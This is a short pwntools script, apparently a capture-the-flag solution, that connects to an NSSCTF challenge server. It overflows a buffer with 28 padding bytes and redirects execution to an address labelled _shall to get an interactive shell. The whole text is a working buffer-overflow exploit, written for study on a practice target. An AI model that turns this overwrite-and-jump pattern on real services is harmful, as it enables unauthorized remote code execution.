from pwn import *

p = remote('node5.anna.nssctf.cn', '24351')
_shall = 0x0804851B
# 28 + _shall
payload = flat(b'a' * 28, _shall)
p.sendline(payload)
p.interactive()